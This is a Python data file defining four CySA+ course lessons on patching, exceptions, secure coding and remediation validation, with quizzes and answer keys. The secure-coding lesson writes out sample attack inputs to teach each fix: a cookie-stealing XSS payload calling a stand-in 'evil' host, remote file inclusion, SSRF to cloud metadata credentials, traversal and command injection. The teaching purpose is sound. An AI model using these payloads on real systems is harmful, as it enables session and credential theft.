from lib import *

OBJ = "CompTIA CySA+ CS0-004 exam objectives, objective 2.3"

L1 = {"id": "m12-l1", "module": "m12", "n": 1, "obj": ["2.3"], "subs": ["Mitigation: patching and configuration management"],
 "title": "Patching and configuration management", "minutes": 40,
 "sources": [OBJ, "NIST SP 800-40 Rev. 4, Guide to Enterprise Patch Management Planning", "NIST SP 800-128, Guide for Security-Focused Configuration Management of Information Systems", "Microsoft Security Update Guide (monthly release cycle)"],
 "slides": [
  S("intro", "Introduction", "Patching is a process, not a button", [
    P("A critical update is released on Tuesday. By Friday, half the servers are patched, a third are waiting for a maintenance window, and a few failed silently. One application team refuses because the last update broke their software. Patching well means planning for all of this."),
    C("must", "Patch and configuration management are repeatable processes: know what you have, get the fix, test it, deploy in stages, verify it, and keep systems from drifting back.", "Most exploited vulnerabilities already had patches available.")],
    "Ask what slows patching most in the learner's environment."),
  S("objectives", "Learning objectives", "By the end of this lesson you can", [
    UL("Describe the patch management lifecycle", "Plan staged deployments with testing and rollback", "Explain configuration management and drift control", "Handle emergency and out-of-band patches")],
    "Objective 2.3 lists patching and configuration management as mitigations."),
  S("cycle", "Visual diagram", "The patch lifecycle", [
    DIAG(SVG("Patch lifecycle", 640, 200, [
      ("inv", 10, 60, 110, 75, "Inventory", "What we run"),
      ("mon", 135, 60, 110, 75, "Monitor", "Advisories"),
      ("prio", 260, 60, 110, 75, "Prioritize", "Risk tiers"),
      ("test", 385, 60, 110, 75, "Test", "Pilot ring"),
      ("deploy", 510, 60, 120, 75, "Deploy, verify", "Rings, rescans", True)],
      "M120 97 L135 97 M245 97 L260 97 M370 97 L385 97 M495 97 L510 97"), {
      "inv": "Accurate hardware and software inventory, so you know which systems a patch applies to.",
      "mon": "Watch vendor bulletins (for example Microsoft's monthly security updates on the second Tuesday), CISA KEV, and scanner results.",
      "prio": "Use the tiers from Module 11 to decide what goes first.",
      "test": "Install on a representative pilot group or test environment first to catch breakage before it spreads.",
      "deploy": "Roll out in rings (pilot, early adopters, broad, critical servers), with rollback plans. Verify with rescans and installation reports, then report compliance."})],
    "Tap each stage."),
  S("config", "Technical explanation", "Configuration management", [
    T(["Practice", "Purpose"],
      ["Secure baselines", "Define approved settings per system type (Module 9)"],
      ["Change control", "Changes are requested, reviewed (often by a change advisory board), approved and recorded"],
      ["Configuration management tools", "Group Policy, Intune or Configuration Manager, Ansible, Puppet, Chef, IaC: apply and enforce settings consistently"],
      ["Drift detection", "Compare running settings against the baseline and alert on differences"],
      ["Version control", "Keep configurations and IaC in version control for review and rollback"]),
    C("tip", "Enforced configuration (tools that reapply settings automatically) fixes drift without tickets; detection-only shows drift but needs someone to act.", "Automation keeps baselines from eroding.")],
    "Ask what causes configuration drift. (Manual changes, emergency fixes, new software.)"),
  S("emergency", "Technical explanation", "Emergency and out-of-band patches", [
    UL("Out-of-band patches are released outside the normal schedule, often for actively exploited flaws",
       "Use an emergency change process: faster approval, smaller test, immediate monitoring, documented afterwards",
       "Prioritize internet-facing and high-value systems first",
       "Have a rollback plan: snapshots, backups or uninstall steps",
       "When patching must wait, apply interim mitigations (Module 11, Lesson 5)"),
    C("warn", "Skipping testing entirely for emergencies risks outages. Test briefly on a small, representative group even under time pressure.", "A broken production system is a different incident.")],
    "Ask the learner to describe a reasonable emergency test."),
  S("demo", "Instructor demonstration", "Watch: a monthly patch cycle", [
    DEMO(("Release", "Monthly updates include a fix for a KEV-listed Windows flaw."),
         ("Prioritize", "Tier 1 for internet-facing servers and domain controllers; Tier 2 for workstations."),
         ("Ring 1", "IT and pilot users on day 1: no issues after 24 hours."),
         ("Rings 2-3", "Workstations days 2-5; servers in their weekend window, with snapshots taken first."),
         ("Verify", "Scanner and endpoint management show 98% compliance; the 2% are offline laptops, chased by the agent when they reconnect.")),
    C("real", "Rings let you patch quickly while containing the damage if an update causes problems.", "Speed and safety aren't opposites with staged rollout.")],
    "Step through."),
  S("check1", "Knowledge checkpoint", "Checkpoint: patching", [
    CHK("c1", "An update must reach 5,000 workstations quickly but could break a line-of-business app. Which approach is BEST?",
        ["Deploy in rings, starting with a pilot group", "Push to all 5,000 at once to save time", "Wait a week for other firms to report issues", "Let each user install it whenever they choose"], 0,
        ["Correct. A pilot ring catches breakage before broad rollout.", "One big push spreads any breakage everywhere.", "Waiting delays protection without control.", "User-driven patching is slow and inconsistent."],
        "Fast, but limit the blast radius.",
        [("Servers keep returning to an insecure setting after admins fix it by hand. What is the BEST long-term fix?",
          ["Enforce the setting with a config tool", "Ask admins to recheck the setting every month", "Record the drift as a risk in the register", "Rescan the servers more often to catch it fast"], 0,
          ["Correct. Enforced configuration prevents drift automatically.", "Manual checks are slow and unreliable.", "Recording the risk doesn't fix it.", "More scans detect drift but don't prevent it."])])],
    "Try both."),
  S("misconceptions", "Common misconceptions", "Patching traps", [
    C("mistake", "'Installed means patched.' Some patches need reboots or config changes to take effect.", "Verify with rescans."),
    C("mistake", "'Patch everything immediately.' Untested patches can cause outages.", "Prioritize and stage."),
    C("mistake", "'Configuration is set once at build.' Drift happens continuously.", "Detect and enforce.")],
    "Quick review."),
  S("exam", "Important examination concepts", "What to expect", [
    UL("Patch lifecycle: inventory, monitor, prioritize, test, deploy, verify", "Rings, rollback plans and maintenance windows", "Configuration management: baselines, change control, enforcement, drift detection", "Emergency and out-of-band patching"),
    C("exam", "If an update could break applications, the BEST answer usually involves testing in a pilot group before broad deployment.", "Staged rollout is the standard answer.")],
    "Keep it short."),
  S("summary", "Lesson summary", "Summary", [
    UL("Patching is a lifecycle; verify after deployment", "Stage rollouts and keep rollback plans", "Enforce baselines and detect drift", "Use emergency change for out-of-band fixes, with brief testing")],
    "Download the summary."),
  S("assess", "Knowledge assessment", "Lesson assessment", [
    AS(AQ("What is the purpose of a pilot ring in patch deployment?", ["To catch problems before broad rollout", "To skip lab testing for critical patches", "To delay patching for lower-risk hosts", "To let users choose a convenient time"], 0, "Pilots limit the impact of faulty updates."),
       AQ("What is configuration drift?", ["Systems moving away from their baseline", "Patches being released out of band", "Scanners using outdated plug-in feeds", "Baselines changing with each new CIS release"], 0, "Drift is divergence from approved settings."),
       AQ("Which step confirms a patch actually fixed the vulnerability?", ["A rescan or install verification", "The vendor's release notes for it", "Approval from the change board", "A reboot of the patched hosts"], 0, "Verification shows the fix took effect."),
       AQ("What is an out-of-band patch?", ["A fix released outside the normal schedule", "A patch delivered over a separate network", "A hotfix applied only to backup servers", "A patch that skips the change process"], 0, "Often released for urgent, exploited flaws."),
       AQ("Who usually reviews and approves significant production changes?", ["A change advisory board", "The vulnerability manager", "The affected system admin", "The external auditor"], 0, "Change control routes changes through review."))],
    "80% passes.")]}

L2 = {"id": "m12-l2", "module": "m12", "n": 2, "obj": ["2.3"], "subs": ["Mitigation: exceptions", "Mitigation: compensating controls"],
 "title": "Exceptions and compensating controls", "minutes": 35,
 "sources": [OBJ, "PCI DSS v4.0, Appendix B (compensating controls) and Appendix C (worksheet)", "NIST SP 800-53 Rev. 5 (control tailoring and compensating controls)", "NIST SP 800-37 Rev. 2 (risk acceptance by authorizing officials)"],
 "slides": [
  S("intro", "Introduction", "When you can't fix it yet", [
    P("A hospital's imaging system runs on an old operating system that the device maker hasn't certified for upgrade. It can't be patched for 18 months. It also can't be switched off: patients need scans. The answer is a documented exception with compensating controls."),
    C("must", "When a fix isn't possible, use a formal exception: justify it, reduce the risk with compensating controls, get the risk owner's approval and set an expiry date.", "Undocumented 'we'll get to it' exceptions become permanent hidden risk.")],
    "Ask the learner to list three controls for the imaging system."),
  S("objectives", "Learning objectives", "By the end of this lesson you can", [
    UL("Describe a good exception process", "Choose compensating controls that reduce a specific risk", "Explain PCI DSS's requirements for compensating controls", "Track and review exceptions over time")],
    "Objective 2.3 lists exceptions and compensating controls."),
  S("process", "Visual diagram", "The exception process", [
    DIAG(SVG("Exception process", 640, 200, [
      ("req", 10, 60, 110, 75, "Request", "Why no fix?"),
      ("assess", 135, 60, 110, 75, "Assess", "Residual risk"),
      ("ctrl", 260, 60, 110, 75, "Controls", "Compensate", True),
      ("approve", 385, 60, 110, 75, "Approve", "Risk owner"),
      ("review", 510, 60, 120, 75, "Track, expire", "Review date")],
      "M120 97 L135 97 M245 97 L260 97 M370 97 L385 97 M495 97 L510 97"), {
      "req": "The system owner explains why remediation isn't possible now (vendor support, business impact, legacy dependency) and when it might be.",
      "assess": "Security assesses the risk: exposure, exploitation status, asset value, and what an attacker could do.",
      "ctrl": "Agree compensating controls that address the specific risk, such as segmentation, extra monitoring or disabling the vulnerable feature.",
      "approve": "A risk owner with authority accepts the residual risk in writing.",
      "review": "Every exception has an expiry date and is reviewed; changes in threat (for example a new KEV entry) trigger early review."})],
    "Tap each stage."),
  S("controls", "Technical explanation", "Choosing compensating controls", [
    T(["Risk", "Compensating control examples"],
      ["Remote exploitation of an unpatchable service", "Network segmentation and firewall rules limiting who can reach it; IPS signatures"],
      ["Credential theft on a legacy host", "Unique local passwords, no privileged logons from it, enhanced monitoring"],
      ["Web flaw awaiting a code fix", "WAF virtual patch; disable the vulnerable function"],
      ["Malware execution on an old OS", "Application allow-listing; removing internet access"],
      ["Missing MFA on a legacy app", "Access only through a jump host or ZTNA gateway that enforces MFA"]),
    C("compare", "A good compensating control addresses the same risk the missing control would have, not an unrelated one. Antivirus doesn't compensate for an exposed vulnerable service.", "Controls must match the threat.")],
    "Ask why antivirus doesn't compensate for an open, vulnerable port."),
  S("pci", "Technical explanation", "PCI DSS compensating controls", [
    UL("Allowed when there's a legitimate, documented technical or business constraint that prevents meeting a requirement as written",
       "Must meet the intent and rigor of the original requirement",
       "Must provide a similar level of defense and go 'above and beyond' other PCI DSS requirements, not just reuse controls already required",
       "Must be commensurate with the extra risk and documented in the compensating controls worksheet; the assessor validates them each assessment"),
    C("remember", "PCI DSS compensating controls: legitimate constraint, meets intent and rigor, above and beyond other requirements, documented and validated.", "These four points appear in compliance questions.")],
    "Point out that PCI DSS v4.0 also offers a customized approach for some requirements, which is different from compensating controls."),
  S("demo", "Instructor demonstration", "Watch: documenting an exception", [
    DEMO(("Request", "Imaging workstation on an unsupported OS; vendor certification for the upgrade is due in 18 months."),
         ("Risk", "Remote code execution flaws exist; the device is reachable from the clinical VLAN."),
         ("Controls", "Move it to its own segment, allowing only the PACS server and vendor support through a monitored jump host; application allow-listing; EDR in monitor mode as certified; alerts on any new connection."),
         ("Approval", "The clinical department head accepts the residual risk; the CISO is consulted."),
         ("Expiry", "Review every 6 months or on any new KEV entry for the OS; expires when the certified upgrade is available.")),
    C("tip", "Write exceptions so a stranger can understand them in a year: what, why, which controls, who approved, when it ends.", "Exceptions outlive the people who wrote them.")],
    "Step through."),
  S("check1", "Knowledge checkpoint", "Checkpoint: exceptions", [
    CHK("c1", "A vulnerable legacy service can't be patched. Which compensating control MOST directly reduces the risk of remote exploitation?",
        ["Restrict access to the service with segmentation", "Install a second antivirus product on the host", "Enable verbose logging and alert on the service", "Move the host to a newer hypervisor cluster"], 0,
        ["Correct. Fewer reachable attackers means less exploitation risk.", "Antivirus doesn't stop exploitation of a network service well.", "Monitoring helps detect exploitation but doesn't reduce the chance of it.", "The hypervisor doesn't change the vulnerable service's exposure."],
        "Address the path the attacker would use.",
        [("Which element is MOST important in an exception record?",
          ["An expiry or review date", "The scanner's plugin output", "The host's IP address only", "A copy of the vendor's EULA"], 0,
          ["Correct. Without an expiry, exceptions become permanent.", "Evidence helps but doesn't control the exception's lifetime.", "Identification alone isn't enough.", "Licence terms don't govern risk acceptance."])])],
    "Try both."),
  S("misconceptions", "Common misconceptions", "Exception traps", [
    C("mistake", "'An exception means we accept the risk forever.' Exceptions expire and must be reviewed.", "Time limits force progress."),
    C("mistake", "'Any extra control counts as compensating.' It must reduce the specific risk.", "Match controls to the threat."),
    C("mistake", "'Security approves exceptions.' Security advises; the risk owner accepts.", "Accountability sits with the business.")],
    "Quick review."),
  S("exam", "Important examination concepts", "What to expect", [
    UL("Exception process: justify, assess, compensate, approve, expire", "Compensating controls must address the same risk", "PCI DSS: legitimate constraint, intent and rigor, above and beyond, documented", "Risk owner accepts residual risk"),
    C("exam", "When asked for the BEST compensating control, pick the one that blocks the attack path of the specific vulnerability.", "Relevance to the threat is the test.")],
    "Keep it short."),
  S("summary", "Lesson summary", "Summary", [
    UL("Exceptions need justification, controls, approval and expiry", "Compensating controls must target the same risk", "PCI DSS sets strict criteria for them", "Review exceptions when threats change")],
    "Download the summary."),
  S("assess", "Knowledge assessment", "Lesson assessment", [
    AS(AQ("Who should formally accept the residual risk of an exception?", ["The accountable risk owner", "The scanning analyst", "The vendor's account manager", "The help desk lead"], 0, "Risk owners accept business risk."),
       AQ("Under PCI DSS, a compensating control must:", ["Meet the intent and rigor of the requirement", "Use controls that other requirements already demand", "Be approved by the acquiring bank in advance", "Be re-validated by the ASV each quarter"], 0, "It must match the original's intent and rigor."),
       AQ("Which is a compensating control for a legacy app that can't support MFA?", ["Access only through an MFA-enforcing gateway", "A longer password expiry period for its users", "Quarterly access reviews for the application", "Extra logging of its failed logon attempts"], 0, "The gateway restores MFA at the access point."),
       AQ("What should trigger an early review of an exception?", ["The flaw being added to the KEV catalog", "A new analyst joining the security team", "The scanner's licence being renewed", "The system owner's annual review cycle"], 0, "New exploitation changes the risk."),
       AQ("Why do exceptions need expiry dates?", ["To stop them becoming permanent hidden risk", "So the finding is removed from future scans", "To meet the scanner vendor's licence terms", "So SLA metrics exclude the host afterwards"], 0, "Expiry forces a fresh decision."))],
    "80% passes.")]}

L3 = {"id": "m12-l3", "module": "m12", "n": 3, "obj": ["2.3"],
 "subs": ["Mitigation: secure coding best practices", "Web vulns (LFI/RFI/injection/XSS)"],
 "title": "Secure coding and web vulnerabilities", "minutes": 50,
 "sources": [OBJ, "OWASP Top 10 (2021)", "OWASP Cheat Sheet Series: SQL Injection Prevention, XSS Prevention, SSRF Prevention, Deserialization", "OWASP Web Security Testing Guide"],
 "slides": [
  S("intro", "Introduction", "Most web flaws are input handled badly", [
    P("A search box passes user input straight into a SQL query. A comment field stores HTML that runs in other users' browsers. An image-preview feature fetches any URL a user supplies, including the cloud metadata service. Each is the same mistake: trusting input."),
    C("must", "Treat all input as untrusted. Validate it on the way in, encode it on the way out, and never let it become code, queries, file paths or URLs without control.", "Injection-style flaws remain among the most damaging web vulnerabilities.")],
    "Ask the learner where input enters a typical web app. (Forms, URLs, headers, cookies, APIs, files.)"),
  S("objectives", "Learning objectives", "By the end of this lesson you can", [
    UL("Recognize SQL injection, XSS, LFI, RFI, directory traversal, SSRF and deserialization flaws", "Match each flaw to its correct fix", "Describe secure coding practices", "Read web attack evidence in requests")],
    "Objective 2.3 lists secure coding and these web vulnerabilities."),
  S("vulns", "Technical explanation", "The common web flaws", [
    T(["Flaw", "Example input", "Fix"],
      ["SQL injection", "id=1 OR 1=1--", "Parameterized queries (prepared statements); least-privilege DB account"],
      ["Cross-site scripting (XSS)", "<script>fetch('//evil/'+document.cookie)</script>", "Context-aware output encoding; CSP as defense in depth; HttpOnly cookies"],
      ["Directory traversal", "file=../../../../etc/passwd", "Map IDs to files server-side; canonicalize and restrict to an allowed directory"],
      ["Local file inclusion (LFI)", "page=../../../../var/log/apache2/access.log", "Allow-list of includable files; never include from user input"],
      ["Remote file inclusion (RFI)", "page=http://198.51.100.9/shell.txt", "Disable remote includes (e.g. PHP allow_url_include off); allow-list"],
      ["Server-side request forgery (SSRF)", "url=http://169.254.169.254/latest/meta-data/", "Allow-list destinations; block internal ranges; IMDSv2"],
      ["Insecure deserialization", "A crafted serialized object in a cookie", "Don't deserialize untrusted data; use safe formats and integrity checks"],
      ["OS command injection", "host=8.8.8.8; cat /etc/passwd", "Avoid shell calls; use safe APIs with argument lists"]),
    C("remember", "Injection is fixed by separating code from data (parameterization), XSS by output encoding, file flaws by allow-lists, SSRF by restricting destinations.", "Match each flaw to its fix in exam questions.")],
    "Go row by row; ask what an attacker gains from each."),
  S("xss", "Visual diagram", "Three kinds of XSS", [
    DIAG(SVG("XSS types", 640, 190, [
      ("refl", 10, 50, 190, 85, "Reflected", "In the request, echoed back"),
      ("stored", 225, 50, 190, 85, "Stored", "Saved, served to others", True),
      ("dom", 440, 50, 190, 85, "DOM-based", "Client-side script")]), {
      "refl": "The payload is in the URL or form and the server reflects it in the response. Victims must be tricked into clicking a crafted link.",
      "stored": "The payload is saved, for example in a comment or profile, and served to every user who views it. Usually the most severe type because it hits many users.",
      "dom": "The page's own JavaScript takes data from the URL or other sources and writes it into the page unsafely; the server may never see the payload."}),
    C("compare", "Input validation helps, but output encoding for the right context (HTML, attribute, JavaScript, URL) is the primary XSS defense.", "Encoding at output is what stops script execution.")],
    "Tap each type."),
  S("practices", "Technical explanation", "Secure coding practices", [
    T(["Practice", "Why"],
      ["Input validation with allow-lists", "Accept only expected formats and lengths"],
      ["Parameterized queries and safe APIs", "Keep data from becoming code"],
      ["Output encoding", "Prevent injected script from running"],
      ["Strong authentication and session management", "Secure, HttpOnly, SameSite cookies; session timeouts"],
      ["Authorization checks on every request", "Prevent BOLA and privilege escalation (Module 3)"],
      ["Safe error handling", "Generic messages to users; details only in logs"],
      ["Secrets management and dependency updates", "No hard-coded credentials; patched libraries (SCA, Module 13)"]),
    C("tip", "Fix the root cause in code, then add defense in depth such as a WAF. A WAF alone can be bypassed with payload variations.", "Compensating controls buy time; code fixes remove the flaw.")],
    "Ask which practice prevents the most severe flaws. (Parameterization and encoding.)"),
  S("demo", "Instructor demonstration", "Watch: reading attack evidence", [
    DEMO(("Log 1", "GET /view?page=../../../../etc/passwd  200 1,834 bytes: traversal or LFI that returned the passwd file. Confirmed issue."),
         ("Log 2", "POST /preview url=http://169.254.169.254/latest/meta-data/iam/security-credentials/  200: SSRF reaching cloud metadata; assume credentials were stolen."),
         ("Log 3", "GET /search?q=%3Cscript%3E...  200 and the response contains the unencoded script: reflected XSS."),
         ("Prioritize", "SSRF first (credential theft), then LFI (file disclosure), then XSS."),
         ("Fix", "Destination allow-list and IMDSv2; server-side file mapping; output encoding. Rotate the exposed cloud role credentials.")),
    C("warn", "A successful SSRF against cloud metadata means the instance role's credentials may be compromised. Rotate them and review their recent use.", "The web flaw has become a cloud identity incident.")],
    "Step through."),
  S("check1", "Knowledge checkpoint", "Checkpoint: flaw and fix", [
    CHK("c1", "A request contains page=http://198.51.100.9/shell.txt and the server executes the remote file. What is this, and the BEST fix?",
        ["RFI; disable remote includes, allow-list pages", "SSRF; block the server's outbound web traffic", "LFI; restrict includes to the web root folder", "Command injection; avoid calling the shell"], 0,
        ["Correct. Including and executing a remote file is RFI.", "SSRF makes the server fetch a URL, but here the file is included and executed as code.", "LFI includes local files; this one comes from a remote server.", "No shell command is built from the input."],
        "The remote file is included as code.",
        [("A comment containing <script> runs in every visitor's browser. Which XSS type is this?",
          ["Stored XSS", "Reflected XSS", "DOM-based XSS", "Self-XSS"], 0,
          ["Correct. The payload is saved and served to others.", "Reflected XSS isn't saved; it's echoed from the request.", "DOM XSS happens in client-side script handling.", "Self-XSS only affects the person pasting the payload."])])],
    "Try both."),
  S("misconceptions", "Common misconceptions", "Secure coding traps", [
    C("mistake", "'Input validation alone stops injection.' Parameterization and encoding are the primary controls.", "Validation is a layer, not the fix."),
    C("mistake", "'A WAF fixes SQL injection.' It filters known patterns; variants get through.", "Fix the query."),
    C("mistake", "'SSRF is just a web bug.' In the cloud it often leads to credential theft.", "Treat SSRF to metadata as high severity.")],
    "Quick review."),
  S("exam", "Important examination concepts", "What to expect", [
    UL("SQLi: parameterized queries", "XSS (reflected, stored, DOM): output encoding, CSP", "Traversal, LFI, RFI: allow-lists, no user-controlled includes", "SSRF: destination allow-lists, block internal ranges, IMDSv2; deserialization: avoid untrusted data"),
    C("exam", "Expect a request or log line and a question about which vulnerability it shows. Look at the parameter: SQL syntax, script tags, ../ paths, URLs to internal addresses or remote files.", "The payload's shape names the flaw.")],
    "Keep it short."),
  S("summary", "Lesson summary", "Summary", [
    UL("Treat all input as untrusted", "Parameterize queries; encode output", "Allow-list files and destinations", "Fix in code; use WAFs as defense in depth")],
    "Download the summary."),
  S("assess", "Knowledge assessment", "Lesson assessment", [
    AS(AQ("Which input MOST likely indicates directory traversal?", ["file=../../../../etc/passwd", "id=1 UNION SELECT name", "q=<img src=x onerror=alert(1)>", "host=8.8.8.8; whoami"], 0, "../ sequences climb out of the intended directory."),
       AQ("What is the PRIMARY defense against XSS?", ["Context-aware output encoding", "Parameterized database queries", "Disabling remote file includes", "Blocking internal IP ranges"], 0, "Encoding stops browsers treating input as script."),
       AQ("A URL parameter makes the server request http://169.254.169.254/. What flaw is this?", ["Server-side request forgery", "Remote file inclusion", "Reflected cross-site scripting", "Insecure deserialization"], 0, "The server fetches an attacker-chosen internal URL."),
       AQ("What is the BEST fix for OS command injection?", ["Use safe APIs instead of shell commands", "Escape the input with HTML encoding first", "Run the web server as a non-root account", "Block semicolons in the input with a WAF"], 0, "Avoid passing input to a shell. HTML encoding doesn't stop shell metacharacters, a non-root account only limits damage, and WAF blocks are easy to bypass with other separators."),
       AQ("Which is the root-cause fix rather than a compensating control for SQLi?", ["Parameterized queries", "A WAF SQLi signature", "Stored procedures only", "Input length limits"], 0, "Parameterization fixes the code. WAF signatures and length limits reduce exposure, and stored procedures can still be injectable if they build SQL from input."))],
    "80% passes.")]}

L4 = {"id": "m12-l4", "module": "m12", "n": 4, "obj": ["2.3"], "subs": ["Validation of remediation"],
 "title": "Validating remediation", "minutes": 30,
 "sources": [OBJ, "NIST SP 800-40 Rev. 4", "NIST SP 800-115"],
 "slides": [
  S("intro", "Introduction", "'Fixed' is a claim; validation is proof", [
    P("A ticket is closed as 'Patched'. Three weeks later the same finding appears on the next scan. The patch was installed, but the service was never restarted, so the old vulnerable code was still running. Closing tickets without validation creates false confidence."),
    C("must", "Remediation isn't done until it's verified: rescan or test, confirm the finding is gone, and check nothing else broke.", "Validation turns 'we think it's fixed' into evidence.")],
    "Ask who in the learner's organization verifies fixes."),
  S("objectives", "Learning objectives", "By the end of this lesson you can", [
    UL("Choose validation methods for patches, configuration changes and code fixes", "Recognize why fixes fail to take effect", "Close findings with evidence", "Track recurring vulnerabilities")],
    "Objective 2.3 lists validation of remediation."),
  S("methods", "Visual diagram", "How to validate", [
    DIAG(SVG("Validation methods", 640, 190, [
      ("rescan", 10, 50, 145, 85, "Rescan", "Credentialed, targeted", True),
      ("manual", 170, 50, 145, 85, "Manual check", "Version, setting"),
      ("retest", 330, 50, 145, 85, "Re-test", "Repeat the PoC safely"),
      ("monitor", 490, 50, 140, 85, "Monitor", "Recurrence, drift")]), {
      "rescan": "Run a targeted, credentialed rescan of the affected hosts and checks. It's the standard validation and produces evidence for the ticket.",
      "manual": "Check the installed version, registry key, configuration file or running service directly, for example rpm -q, Get-HotFix, or the application's version page.",
      "retest": "For web and application flaws, repeat the original proof of concept in an authorized test to confirm it no longer works.",
      "monitor": "Watch later scans for the finding coming back after rebuilds, image redeployments or configuration drift."})],
    "Tap each method."),
  S("fail", "Technical explanation", "Why fixes don't take effect", [
    T(["Cause", "Example"],
      ["Restart or reboot not done", "Library updated but the service still has the old version loaded"],
      ["Wrong component patched", "OS patched but the vulnerable library bundled in the application wasn't"],
      ["Partial deployment", "Patch failed silently on some hosts"],
      ["Rebuilt from an old image", "Autoscaling launched new instances from an unpatched golden image"],
      ["Configuration reverted", "A deployment or GPO reapplied the old setting"]),
    C("tip", "Fix the source as well as the instance: update golden images, container base images, templates and baselines.", "Otherwise the vulnerability returns with every rebuild.")],
    "Ask how autoscaling can reintroduce fixed vulnerabilities."),
  S("demo", "Instructor demonstration", "Watch: closing with evidence", [
    DEMO(("Finding", "Critical OpenSSL flaw on 14 Linux servers; owners report 'patched'."),
         ("Rescan", "Targeted credentialed rescan: 11 clean; 3 still vulnerable."),
         ("Investigate", "On 2 servers the service wasn't restarted; on 1, the app bundles its own OpenSSL copy."),
         ("Fix", "Restart services; update the bundled library via the vendor's release; rescan shows all 14 clean."),
         ("Close", "Tickets closed with rescan reports attached; the golden image is updated so new servers start patched.")),
    C("real", "Asking for rescan evidence before closing tickets catches a meaningful share of 'fixes' that didn't work.", "Evidence-based closure is basic hygiene.")],
    "Step through."),
  S("check1", "Knowledge checkpoint", "Checkpoint: validation", [
    CHK("c1", "An owner patched a library, but the next scan still flags the vulnerability. What is the MOST likely cause to check first?",
        ["The service wasn't restarted after patching", "The scan ran before the patch finished", "The app bundles its own copy of the library", "The scanner's plug-in is a false positive"], 0,
        ["Correct. Running processes can keep the old library loaded; it's the quickest thing to check.", "Possible, but the next scan still flagged it, so timing is unlikely.", "Possible and worth checking next, but a missed restart is more common and quicker to confirm.", "Assume it's real until a credentialed check shows otherwise."],
        "The fix is installed but not active.",
        [("A vulnerability fixed last month reappears on newly launched cloud instances. What is the BEST long-term fix?",
          ["Update the golden image they launch from", "Patch each new instance as it appears", "Add a startup script that runs updates", "Shorten the instances' maximum lifetime"], 0,
          ["Correct. Fix the source so new instances start patched.", "Manual patching after launch is slow and error-prone.", "Startup updates leave a vulnerable window and can fail; fixing the image is cleaner.", "Short lifetimes don't help if every replacement starts vulnerable."])])],
    "Try both."),
  S("misconceptions", "Common misconceptions", "Validation traps", [
    C("mistake", "'The owner said it's fixed.' Claims need evidence.", "Rescan before closing."),
    C("mistake", "'The next quarterly scan will confirm it.' That's months of unverified risk for critical items.", "Validate critical fixes promptly with targeted scans."),
    C("mistake", "'Fixed once, fixed forever.' Images, templates and drift reintroduce flaws.", "Fix sources and watch for recurrence.")],
    "Quick review."),
  S("exam", "Important examination concepts", "What to expect", [
    UL("Validation: targeted credentialed rescans, manual checks, re-tests", "Why fixes fail: restarts, bundled components, partial deployment, old images, reverted configs", "Close tickets with evidence", "Fix golden images and templates"),
    C("exam", "If asked what to do after remediation, the answer is usually to rescan or otherwise verify, then document.", "Verification is the final step of remediation.")],
    "Keep it short."),
  S("summary", "Lesson summary", "Summary", [
    UL("Verify every critical fix with a rescan or test", "Check restarts, bundled libraries and partial deployments", "Close with evidence", "Fix images and templates so flaws don't return")],
    "Download the summary."),
  S("assess", "Knowledge assessment", "Lesson assessment", [
    AS(AQ("What is the standard way to validate a patch?", ["A targeted credentialed rescan", "The owner's email confirmation", "The vendor's release notes", "A change board approval"], 0, "Rescans provide evidence."),
       AQ("Which cause can make a patched library still appear vulnerable?", ["The service is still running old code", "The host's patch agent is out of date", "The patch was rolled back by the CAB", "The finding has an active exception"], 0, "Processes keep loaded libraries until restarted."),
       AQ("How should a web application fix be validated?", ["Repeat the original test safely", "Check the server's OS patch level", "Ask the developer to confirm it", "Review the commit that fixed it"], 0, "Re-testing the PoC confirms the flaw is gone."),
       AQ("What should be attached when closing a remediation ticket?", ["Evidence such as a clean rescan", "The original scan report only", "The owner's signature alone", "A screenshot of the patch download"], 0, "Closure needs proof of the fix."),
       AQ("Why update golden images after patching?", ["New systems would otherwise start vulnerable", "Images must match the CMDB's software records", "Scanners can't assess hosts built from old images", "It shortens future patch windows for each host"], 0, "Rebuilds from old images reintroduce flaws."))],
    "80% passes.")]}

LESSONS = [L1, L2, L3, L4]
